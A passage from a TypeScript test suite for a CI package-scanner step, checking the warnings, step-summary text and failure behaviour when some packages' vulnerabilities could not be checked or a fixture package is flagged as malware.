        (result) => ({ result, error: undefined }),
        (error: Error) => ({ result: undefined, error }),
      );

      return { ...outcome, stdout, writes: fsModule.writes };
    }

    it("passes with a warning by default", async () => {
      const { result, stdout, writes } = await runWithUnchecked({});

      expect(result?.vulnerabilityUncheckedCount).toBe(3);
      expect(stdout).toEqual([
        "::warning title=PackageScanner::Vulnerabilities could not be checked for 3 of 12 packages, because the vulnerability database did not respond or their exact release is not known, as for a branch or a range. Re-run the scan, and do not treat them as clean when they are still listed.",
      ]);
      expect(writes).toContainEqual({
        path: "/tmp/github-output.txt",
        value: "vulnerability-unchecked-count=3\n",
      });
      const summary = writes.find((write) => write.path === "/tmp/step-summary.md")?.value;
      expect(summary).toContain(
        "| Vulnerabilities not checked | 3 |\n| Vulnerabilities accepted | 0 |\n\n> [!WARNING]\n> Vulnerabilities could not be checked for 3 packages",
      );
      expect(summary).toContain("unchecked packages disabled.");
    });

    it("fails after reporting when fail-on-unchecked-vulnerabilities is true", async () => {
      const { error, stdout, writes } = await runWithUnchecked({
        PACKAGE_SCANNER_FAIL_ON_UNCHECKED_VULNERABILITIES: "true",
      });

      expect(error?.message).toBe(
        "PackageScanner: vulnerabilities could not be checked for packages: 3",
      );
      expect(stdout).toHaveLength(1);
      expect(writes.at(-1)?.value).toContain("unchecked packages enabled.");
    });

    it("still warns when the step fails because of malware", async () => {
      const { error, stdout } = await runWithUnchecked(
        { PACKAGE_SCANNER_FAIL_ON_UNCHECKED_VULNERABILITIES: "true" },
        { malware: [{ packageName: "bad-pkg", version: "1.0.0" }] },
      );

      expect(error?.message).toBe("PackageScanner: malicious packages detected: 1");
      expect(stdout.filter((line) => line.startsWith("::warning"))).toHaveLength(1);
    });

    it("stays quiet and passes when every package was checked", async () => {
      const { result, stdout, writes } = await runWithUnchecked(
        { PACKAGE_SCANNER_FAIL_ON_UNCHECKED_VULNERABILITIES: "true" },
        { summary: { total: 12, vulnerabilityCount: 0 } },
      );

      expect(result?.vulnerabilityUncheckedCount).toBe(0);
      expect(stdout).toEqual([]);
      expect(writes.at(-1)?.value).not.toContain("[!WARNING]");
    });

    it("omits the total from the warning when the response has none", () => {
      expect(formatUncheckedWarning(3, null)).toContain("checked for 3 packages, because");
    });
  });
});
